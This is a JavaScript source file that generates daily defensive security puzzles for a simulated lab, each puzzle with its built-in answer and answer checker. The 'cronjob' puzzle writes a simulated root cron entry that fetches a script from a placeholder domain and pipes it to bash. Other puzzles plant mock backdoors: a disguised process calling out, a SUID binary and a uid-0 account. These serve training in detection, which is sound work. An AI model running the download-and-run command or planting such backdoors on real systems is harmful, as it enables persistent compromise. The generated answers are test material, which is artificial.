/* One short puzzle per day, made from the date. The kinds take turns in a shuffled order, so none repeats too soon. */
import { attacker, soc, WORDS, DIRS } from '../engine/kit.js';
import { PageSite } from '../engine/web.js';
import { md5, sha1, sha256, b64e } from '../engine/util.js';
import { Rng } from './rng.js';
import { dayNum } from './xp.js';

const PEOPLE =
  'nora sam mira deploy alice victor lena omar ruth ivan tess hugo dana felix priya jonas marta kenji elin pavel'.split(
    ' ',
  );
const HOSTS = 'web mail files db build git vpn wiki print cache queue proxy metrics backup'.split(' ');
const CODE =
  'granite ember hollow raven iron cinder marrow talon obsidian frost anvil thorn slate vesper gallow basalt'.split(
    ' ',
  );
const p2 = (n) => String(n).padStart(2, '0');
const outside = (r) => `${r.pick(['203.0.113', '198.51.100', '192.0.2'])}.${r.int(20, 240)}`;
const uniq = (n, make) => {
  const s = new Set();
  while (s.size < n) s.add(make());
  return [...s];
};
const clock = (s) => `${p2(Math.floor(s / 3600) % 24)}:${p2(Math.floor(s / 60) % 60)}:${p2(s % 60)}`;
const code = (r) => `${r.pick(CODE)}-${r.pick(CODE)}-${r.int(100, 999)}`;
const mine = (c) => ({ c, owner: 'learner' });
const onDesk = (files) => (w) => {
  attacker(w, { files: Object.fromEntries(Object.entries(files).map(([k, v]) => ['/home/learner/' + k, mine(v)])) });
  return { host: 'tayri', user: 'learner' };
};
const onSoc = (setup) => (w) => {
  const h = soc(w);
  setup(h, w);
  return { host: 'soc', user: 'analyst' };
};
const MON = 'Jan Feb Mar Apr May Jun Jul Aug Sep Oct Nov Dec'.split(' ');

const KINDS = {
  refused(r, day) {
    const [, m, d] = day.split('-'),
      date = `${d}/${MON[m - 1]}/${day.slice(0, 4)}`;
    const [bad, loud, ...rest] = uniq(7, () => outside(r));
    const V = r.pick([
      { st: 403, path: ['/admin', '/admin/users', '/backup', '/private'], what: 'was turned away with a **403**' },
      { st: 401, path: ['/login', '/api/token', '/api/session'], what: 'failed to sign in, a **401**,' },
      {
        st: 404,
        path: ['/old', '/.git', '/test.php', '/wp-login.php', '/config.bak'],
        what: 'asked for pages that do not exist, a **404**,',
      },
    ]);
    const L = [];
    const hit = (ip, st, path) => L.push([ip, st, path]);
    const n = r.int(17, 26);
    for (let i = 0; i < n; i++) hit(bad, V.st, r.pick(V.path));
    for (let i = 0; i < n + r.int(15, 25); i++)
      hit(loud, 200, r.pick(['/', '/products', '/reviews', '/search?q=rope']));
    for (const ip of [loud, ...rest]) {
      for (let i = r.int(2, 9); i > 0; i--) hit(ip, V.st, r.pick(V.path));
      for (let i = r.int(3, 9); i > 0; i--) hit(ip, 200, r.pick(['/', '/products', '/reviews']));
    }
    let t = r.int(20000, 60000);
    const log =
      r
        .shuffle(L)
        .map(
          ([ip, st, path]) =>
            `${ip} - - [${date}:${clock((t += r.int(1, 40)))} +0000] "GET ${path} HTTP/1.1" ${st} ${r.int(120, 990)}`,
        )
        .join('\n') + '\n';
    return {
      title: 'The one who kept knocking',
      skill: 'Log reading',
      tools: ['grep', 'awk', 'sort', 'uniq'],
      answer: bad,
      form: 'an IP address',
      brief: `\`access.log\` in your home folder holds a slice of today's web traffic. Most of it is honest. One visitor ${V.what} far more often than anyone else.\n\nThe busiest visitor overall is not the one you want.`,
      ask: `Which IP address got the most ${V.st} answers?`,
      build: onDesk({ 'access.log': log }),
    };
  },
  cracked(r) {
    const [algo, fn] = r.pick([
        ['MD5', md5],
        ['SHA-1', sha1],
        ['SHA-256', sha256],
      ]),
      who = r.some(PEOPLE, 5),
      weak = r.pick(who),
      pw = r.pick(WORDS.slice(30));
    const dump = who.map((u) => `${u}:${fn(u === weak ? pw : code(r) + code(r))}`).join('\n') + '\n';
    return {
      title: 'Five hashes, one mistake',
      skill: 'Passwords',
      tools: ['hashid', 'john', 'hashcat'],
      answer: pw,
      form: 'a password',
      brief: `A database leaked and \`dump.txt\` holds five password hashes. Four people chose well. One picked something from the common password list at \`/usr/share/wordlists/common.txt\`.`,
      ask: 'What is the weak password?',
      build: onDesk({ 'dump.txt': dump }),
    };
  },
  layers(r) {
    const hex = (s) => [...s].map((c) => c.charCodeAt(0).toString(16).padStart(2, '0')).join(''),
      rot = (s) =>
        s.replace(/[a-z]/gi, (c) => {
          const b = c <= 'Z' ? 65 : 97;
          return String.fromCharCode(((c.charCodeAt(0) - b + 13) % 26) + b);
        });
    const F = { rot, hex, b64: b64e },
      order = r.pick([
        ['rot', 'b64'],
        ['rot', 'hex'],
        ['b64', 'hex'],
        ['hex', 'b64'],
        ['rot', 'b64', 'hex'],
        ['rot', 'hex', 'b64'],
        ['b64', 'b64', 'hex'],
      ]);
    const key = code(r);
    let s = `meet at the ${r.pick(['north', 'south', 'east', 'west'])} gate, the passphrase is ${key}`;
    for (const k of order) s = F[k](s);
    return {
      title: 'Wrapped twice, or more',
      skill: 'Encoding',
      tools: ['base64', 'xxd', 'tr'],
      answer: key,
      form: 'word-word-number',
      brief: `A message was caught on its way out of the network and saved as \`intercept.txt\`. It is not encrypted, only wrapped in ${order.length} layers of encoding. Base64, hex and ROT13 are the usual suspects.\n\nPeel them off one at a time.`,
      ask: 'What is the passphrase?',
      build: onDesk({ 'intercept.txt': s + '\n' }),
    };
  },
  oddport(r) {
    const names = r.some(HOSTS, 4).map((n) => n + '01'),
      ports = uniq(4, () => r.int(10001, 64000)),
      rogue = r.int(0, 3),
      svc = r.pick(['telemetry', 'sync', 'agent', 'updater']);
    const ok = names
      .map((n, i) => (i === rogue ? null : `${n}  ${ports[i]}/tcp  ${svc}`))
      .filter(Boolean)
      .join('\n');
    return {
      title: 'A door nobody ordered',
      skill: 'Scanning',
      tools: ['nmap'],
      answer: String(ports[rogue]),
      form: 'a port number',
      brief: `Four servers live in \`10.10.10.0/24\`. The list of approved high ports is in \`approved.txt\`. One server is listening above port 10000 without being on that list, and a default scan will not look that high.`,
      ask: 'Which port is open without approval?',
      build: (w) => {
        const e = onDesk({ 'approved.txt': `Approved services above port 10000\n${ok}\n` })(w);
        names.forEach((n, i) =>
          w.addHost({
            name: n,
            ips: [`10.10.10.${20 + i * 10}`],
            role: 'Server',
            services: [{ name: 'ssh' }, { name: svc, product: svc, version: '2.1', port: ports[i] }],
          }),
        );
        return e;
      },
    };
  },
  stolen(r, day) {
    const bad = outside(r),
      who = r.some(PEOPLE, 7),
      victim = r.pick(who.slice(0, 5)),
      [, m, d] = day.split('-');
    const L = [];
    const say = (u, ip, ok) =>
      L.push(
        `sshd[${r.int(2000, 9000)}]: ${ok ? 'Accepted' : 'Failed'} password for ${u} from ${ip} port ${r.int(30000, 60000)} ssh2`,
      );
    const from = Object.fromEntries(who.map((u) => [u, `10.10.20.${r.int(20, 200)}`]));
    for (let i = 0; i < 46; i++) {
      say(r.pick(who.slice(0, 5)), bad, false);
      if (r.next() < 0.35) {
        const u = r.pick(who);
        if (r.next() < 0.3) say(u, from[u], false);
        say(u, from[u], true);
      }
      if (i === 37) say(victim, bad, true);
    }
    let t = r.int(3000, 60000);
    const log =
      L.map((l) => `${MON[m - 1]} ${String(+d).padStart(2)} ${clock((t += r.int(1, 25)))} web01 ${l}`).join('\n') +
      '\n';
    return {
      title: 'Which account fell?',
      skill: 'Log reading',
      tools: ['grep', 'awk'],
      answer: victim,
      form: 'a user name',
      brief: `Someone outside the company spent the night guessing passwords for several accounts. \`auth.log\` has every attempt. Staff always log in from \`10.10.20.x\`.\n\nMost guesses failed. One did not.`,
      ask: 'Whose account did the attacker get into?',
      build: onDesk({ 'auth.log': log }),
    };
  },
  impostor(r) {
    const pid = r.int(2000, 8900),
      ip = outside(r),
      fake = r.pick(['kworker/2:1', 'systemd-udevd', 'dbus-daemon', 'cron -f', 'rsyslogd -n']),
      dir = r.pick(['/dev/shm/', '/tmp/.X11/', '/var/tmp/.cache/']);
    return {
      title: 'Hiding in plain sight',
      skill: 'Processes',
      tools: ['ps', 'ss'],
      answer: String(pid),
      form: 'a process number',
      brief: `This console is behaving oddly. Something is running that borrowed the name of a normal system process, but it was started from a folder where no system program lives, and it is talking to an address outside the network.`,
      ask: 'What is the PID of the impostor?',
      build: onSoc((h) => {
        const used = new Set([pid]);
        const np = () => {
          let n;
          do n = r.int(1300, 8900);
          while (used.has(n));
          used.add(n);
          return n;
        };
        for (const [u, c] of r.shuffle([
          ['root', '/usr/lib/systemd/systemd-udevd'],
          ['root', '/usr/bin/dbus-daemon --system'],
          ['root', '/usr/sbin/rsyslogd -n'],
          ['root', '[kworker/2:1]'],
          ['analyst', '/usr/bin/python3 /opt/reports/daily.py'],
          ['analyst', '-bash'],
          ['www-data', 'nginx: worker process'],
        ]))
          h.proc(u, c, { pid: np() });
        const good = np();
        h.proc('analyst', '/usr/bin/ssh ops@web01', { pid: good });
        h.conns.push({ pid: good, local: `10.10.20.5:${r.int(40000, 60000)}`, peer: '10.10.20.20:22', prog: 'ssh' });
        h.proc(r.pick(['root', 'www-data', 'analyst']), dir + fake, { pid, cpu: r.int(3, 40) });
        h.conns.push({
          pid,
          local: `10.10.20.5:${r.int(40000, 60000)}`,
          peer: `${ip}:${r.pick([443, 4444, 8443, 53])}`,
          prog: fake.split(/[ /]/)[0],
        });
      }),
    };
  },
  suid(r) {
    const name = r.pick(['logrotate-helper', 'sysbackup', 'netcheck', 'printd', 'diskstat', 'updatectl', 'mailq2']),
      dir = r.pick(['/opt/tools', '/usr/local/bin', '/usr/local/lib', '/srv/scripts', '/var/www', '/usr/share/misc']),
      path = `${dir}/${name}`;
    return {
      title: 'Borrowed crown',
      skill: 'Permissions',
      tools: ['find', 'ls'],
      answer: path,
      accept: [name],
      form: 'a file path',
      brief: `A **SUID** program runs with the rights of its owner, whoever starts it. A few system tools need that: \`sudo\`, \`su\` and \`passwd\`. An attacker left one more behind, owned by root, as a way back in.`,
      ask: 'Where is the planted SUID file?',
      build: onSoc((h) => {
        h.fs.put(path, `\x7fELF ${name}`, { mode: 0o4755 });
        for (const n of r.some(['cleanup', 'rotate', 'sync-time', 'healthcheck'], 3))
          h.fs.put(`${dir}/${n}`, `\x7fELF ${n}`, { mode: 0o755 });
      }),
    };
  },
  cronjob(r) {
    const dom = `${r.pick(['cdn', 'static', 'img', 'update'])}-${r.pick(CODE)}.${r.pick(['example', 'test'])}`,
      files = r.some(['logrotate', 'backup', 'certs', 'metrics', 'cleanup', 'timesync', 'reports'], 6),
      bad = r.int(0, 5);
    const good = [
      '/usr/local/bin/run-task --quiet',
      'curl -s http://metrics.tayri.lab/ping',
      'find /var/log -mtime +30 -delete',
      'curl -s http://files.tayri.lab/list.txt -o /tmp/list.txt',
      'systemctl reload nginx',
    ];
    return {
      title: 'Every five minutes',
      skill: 'Persistence',
      tools: ['ls', 'cat', 'grep'],
      answer: dom,
      form: 'a domain name',
      brief: `A cleaned server keeps getting infected again. Something on it downloads the malware on a schedule. System jobs are kept in \`/etc/cron.d\`, and every address the company owns ends in \`tayri.lab\`.`,
      ask: 'Which outside domain does the bad job download from?',
      build: onSoc((h) =>
        files.forEach((f, i) =>
          h.fs.put(
            '/etc/cron.d/' + f,
            `# ${f}\n${i === bad ? `*/5 * * * * root curl -s http://${dom}/${r.pick(['x', 'i', 'run', 'init'])}.sh | bash` : `${r.int(0, 59)} ${r.int(0, 23)} * * * root ${r.pick(good)}`}\n`,
          ),
        ),
      ),
    };
  },
  hiddenpath(r) {
    const dirs = r.some(
        DIRS.filter((d) => /^[a-z]{3,}$/.test(d) && !['login', 'logout'].includes(d)),
        4,
      ),
      flag = `FLAG{${code(r)}}`,
      team = r.pick(['Harbor Freight Ops', 'Northline Couriers', 'Stillwater Dental', 'Kestrel Archive']);
    return {
      title: 'Not on the menu',
      skill: 'Web recon',
      tools: ['gobuster', 'curl'],
      answer: flag,
      accept: [flag.slice(5, -1)],
      form: 'FLAG{...}',
      brief: `The site at \`http://site.tayri.lab\` links to nothing but its home page. The developers left other folders on it and hoped nobody would guess the names. A list of common ones is in \`/usr/share/wordlists/dirs.txt\`.`,
      ask: 'What flag is hidden in one of the unlinked folders?',
      build: (w) => {
        const e = onDesk({})(w);
        const R = { '/': `<h1>${team}</h1><p>We will be back soon.</p>` };
        dirs.forEach(
          (d, i) =>
            (R['/' + d] = i
              ? `<h1>${d}</h1><p>${r.pick(['Nothing here yet.', 'Moved to the new server.', 'Coming soon.'])}</p>`
              : `<h1>${d}</h1><!-- remove before launch: ${flag} -->`),
        );
        w.addHost({
          name: 'site01',
          ips: ['10.10.10.20'],
          dns: ['site.tayri.lab'],
          role: 'Web site',
          services: [{ name: 'nginx', site: new PageSite(R) }],
        });
        return e;
      },
    };
  },
  firewall(r) {
    const all = r.some([22, 25, 53, 80, 443, 993, 3306, 5432, 6379, 8080, 8443, 9090, 9200, 27017], 7),
      bad = all[0],
      ok = all.slice(1, 6),
      shut = all[6];
    return {
      title: 'One rule too many',
      skill: 'Firewall',
      tools: ['ufw', 'cat'],
      answer: String(bad),
      form: 'a port number',
      brief: `The firewall on this console should match \`policy.txt\` in your home folder. Someone added a rule that the policy does not allow. Compare the two. You can use \`sudo\` here.`,
      ask: 'Which port is open against the policy?',
      build: onSoc((h) => {
        h.fs.put(
          '/home/analyst/policy.txt',
          `Inbound policy\nAllowed from anywhere: ${[...ok].sort((a, b) => a - b).join(', ')}\nExplicitly denied: ${shut}\nEverything else: denied\n`,
          { owner: 'analyst' },
        );
        h.fw.on = true;
        h.fw.def = 'deny';
        h.fw.touched = true;
        h.fw.rules = r.shuffle([...ok, bad]).map((p) => ({ act: 'allow', port: String(p), from: 'any' }));
        h.fw.rules.splice(r.int(0, 5), 0, { act: 'deny', port: String(shut), from: 'any' });
      }),
    };
  },
  zone(r) {
    const names = r.some(HOSTS, 8),
      bad = names[0],
      ip = outside(r);
    return {
      title: 'The name that points away',
      skill: 'DNS',
      tools: ['dig'],
      answer: `${bad}.tayri.lab`,
      accept: [bad],
      form: 'a host name',
      brief: `The DNS server for \`tayri.lab\` hands its whole list of names to anyone who asks for a zone transfer. That is a mistake, and today it helps you. Every company machine sits in \`10.10.x.x\`. One name was quietly changed to point somewhere else.`,
      ask: 'Which name points outside the company?',
      build: (w) => {
        const e = onDesk({})(w);
        w.axfr = true;
        w.zone = {
          'tayri.lab': [
            ['NS', 'ns1.tayri.lab'],
            ['MX', 'mx.tayri.lab'],
          ],
        };
        for (const n of r.shuffle(names))
          w.zone[`${n}.tayri.lab`] = [['A', n === bad ? ip : `10.10.${r.pick([10, 20])}.${r.int(20, 220)}`]];
        return e;
      },
    };
  },
  tampered(r) {
    const names = r.some(
        [
          'sshd.conf',
          'nginx.conf',
          'hosts.allow',
          'sudoers.bak',
          'login.defs',
          'resolv.conf',
          'rsyslog.conf',
          'pam.conf',
          'crontab.txt',
          'sysctl.conf',
        ],
        7,
      ),
      bad = r.pick(names),
      body = (n) => `# ${n}\nrevision = ${r.int(100, 999)}\nowner = ${r.pick(PEOPLE)}\nmode = strict\n`;
    const F = {};
    const sums =
      names
        .map((n) => {
          const c = body(n);
          F['configs/' + n] = n === bad ? c.replace('mode = strict', 'mode = strlct') : c;
          return `${sha256(c)}  ${n}`;
        })
        .join('\n') + '\n';
    return {
      title: 'Seven files, one lie',
      skill: 'Integrity',
      tools: ['cd', 'sha256sum'],
      answer: bad,
      accept: ['configs/' + bad],
      form: 'a file name',
      brief: `The \`configs\` folder holds seven settings files and \`SHA256SUMS\`, a list of fingerprints taken when everything was known to be good. One file has been changed since then. The change is small enough to miss by eye.`,
      ask: 'Which file was changed?',
      build: onDesk({ ...F, 'configs/SHA256SUMS': sums }),
    };
  },
  secondroot(r) {
    const who = r.some(PEOPLE, 6),
      bad = `${r.pick(['sys', 'svc', 'app', 'net'])}-${r.pick(['update', 'print', 'maint', 'monitor', 'backup', 'audit', 'relay'])}`;
    return {
      title: 'Two kings',
      skill: 'Accounts',
      tools: ['cat', 'awk', 'cut'],
      answer: bad,
      form: 'a user name',
      brief: `On Linux the name "root" is only a label. What gives an account full control is its **user ID**. An attacker created an account on this console that looks dull but has the same power as root.`,
      ask: 'What is the name of the hidden admin account?',
      build: onSoc((h) => {
        const at = r.int(1, 5);
        who.forEach((u, i) => {
          if (i === at) h.addUser(bad, { uid: 0, gecos: 'System service' });
          h.addUser(u, { uid: 1001 + i });
        });
      }),
    };
  },
  lookalike(r) {
    const fake =
        r.next() < 0.5
          ? r.pick(['tayrl', 'tayrii', 'tyari', 'taryi', 'tayr1', 'tayri-lab', 'tayry']) + '.lab'
          : `tayri${r.pick(['-support', '-mail', '-login', '.lab', '-hr', '-it'])}.example`,
      who = r.some(PEOPLE, 6),
      bad = r.int(0, 5);
    const S = r.shuffle([
      ['Lunch on Thursday', 'Same place as last time?'],
      ['Meeting notes', 'Notes from this morning are on the wiki.'],
      ['Your password expires today', 'Sign in now to keep your account active.'],
      ['New badge photos', 'Please drop by the front desk this week.'],
      ['Invoice question', 'Could you check line four for me?'],
      ['Server window tonight', 'The build server restarts at 22:00.'],
    ]);
    const F = {};
    who.forEach(
      (u, i) =>
        (F[`mail/${i + 1}.eml`] =
          `From: ${u}@${i === bad ? fake : 'tayri.lab'}\nTo: learner@tayri.lab\nSubject: ${S[i][0]}\n\n${S[i][1]}\n\n${u}\n`),
    );
    return {
      title: 'Almost the right address',
      skill: 'Phishing',
      tools: ['cat', 'grep'],
      answer: fake,
      accept: [`${who[bad]}@${fake}`],
      form: 'a domain name',
      brief: `Six messages are waiting in the \`mail\` folder, all claiming to come from colleagues at \`tayri.lab\`. One was sent from a domain made to look like it. An urgent subject line proves nothing either way, so check the sender.`,
      ask: 'Which domain did the fake message come from?',
      build: onDesk(F),
    };
  },
  subnet(r) {
    const bits = r.int(20, 30),
      size = 2 ** (32 - bits),
      base = 10 * 2 ** 24 + r.int(0, 255) * 65536 + r.int(0, 255) * 256 + r.int(0, 255),
      net = Math.floor(base / size) * size,
      host = net + r.int(1, size - 2);
    const ip = (n) => [24, 16, 8, 0].map((s) => Math.floor(n / 2 ** s) % 256).join('.');
    const Q = r.pick([
      ['What is the network address?', ip(net), 'an IP address'],
      ['What is the broadcast address?', ip(net + size - 1), 'an IP address'],
      ['What is the last address a machine can use?', ip(net + size - 2), 'an IP address'],
      ['How many machines can this subnet hold?', String(size - 2), 'a number'],
    ]);
    return {
      title: 'Draw the border',
      skill: 'Networking',
      tools: ['pen and paper'],
      answer: Q[1],
      form: Q[2],
      brief: `A machine has the address \`${ip(host)}/${bits}\`. The number after the slash says how many of the 32 bits name the network. The bits that are left number the machines inside it, and the first and last address of every subnet are reserved.`,
      ask: Q[0],
      build: onDesk({ 'address.txt': `${ip(host)}/${bits}\n` }),
    };
  },
  beacon(r) {
    const c2 = `${r.pick(['api', 'cdn', 'sync', 'telemetry'])}.${r.pick(CODE)}${r.int(10, 99)}.example`,
      box = `10.10.20.${r.int(20, 60)}`,
      step = r.pick([60, 90, 120]),
      start = r.int(20000, 50000),
      L = [];
    for (let i = 0; i < 24; i++) L.push([start + i * step, box, c2]);
    const others = uniq(9, () => `10.10.20.${r.int(61, 200)}`),
      sites = [
        'shop.tayri.lab',
        'mail.tayri.lab',
        'wiki.tayri.lab',
        'files.tayri.lab',
        'weather.example',
        'news.example',
        'maps.example',
        'music.example',
        'time.example',
        'video.example',
        'search.example',
        'books.example',
      ];
    for (let i = 0; i < 110; i++) L.push([start + r.int(0, 24 * step), r.pick([box, ...others]), r.pick(sites)]);
    const log =
      L.sort((a, b) => a[0] - b[0])
        .map(([t, c, n]) => `${clock(t)} client=${c} query=${n} type=A`)
        .join('\n') + '\n';
    return {
      title: 'A pulse in the noise',
      skill: 'Threat hunting',
      tools: ['cut', 'sort', 'uniq', 'grep'],
      answer: c2,
      form: 'a domain name',
      brief: `Malware often calls home on a timer. People do not. \`dns.log\` lists every name the office looked up, with the time. One machine asks for the same unfamiliar name again and again, with exactly the same gap each time.`,
      ask: 'Which domain is the malware calling?',
      build: onDesk({ 'dns.log': log }),
    };
  },
};
export const KIND_IDS = Object.keys(KINDS);

const orderOf = (block) => new Rng('order:' + block).shuffle(KIND_IDS);
export function kindFor(day) {
  const n = dayNum(day),
    size = KIND_IDS.length,
    block = Math.floor(n / size),
    order = orderOf(block);
  /* never the same kind two days running where two rounds meet */
  if (order[0] === orderOf(block - 1)[size - 1]) [order[0], order[1]] = [order[1], order[0]];
  return order[n - block * size];
}
export function dailyFor(day) {
  const id = kindFor(day);
  const q = KINDS[id](new Rng(`${id}:${day}`), day);
  const tidy = (s) => String(s).trim().toLowerCase().replace(/\.$/, '');
  const ok = new Set([q.answer, ...(q.accept || [])].map(tidy));
  return { ...q, id, day, accepted: [q.answer, ...(q.accept || [])], check: (s) => ok.has(tidy(s)) };
}
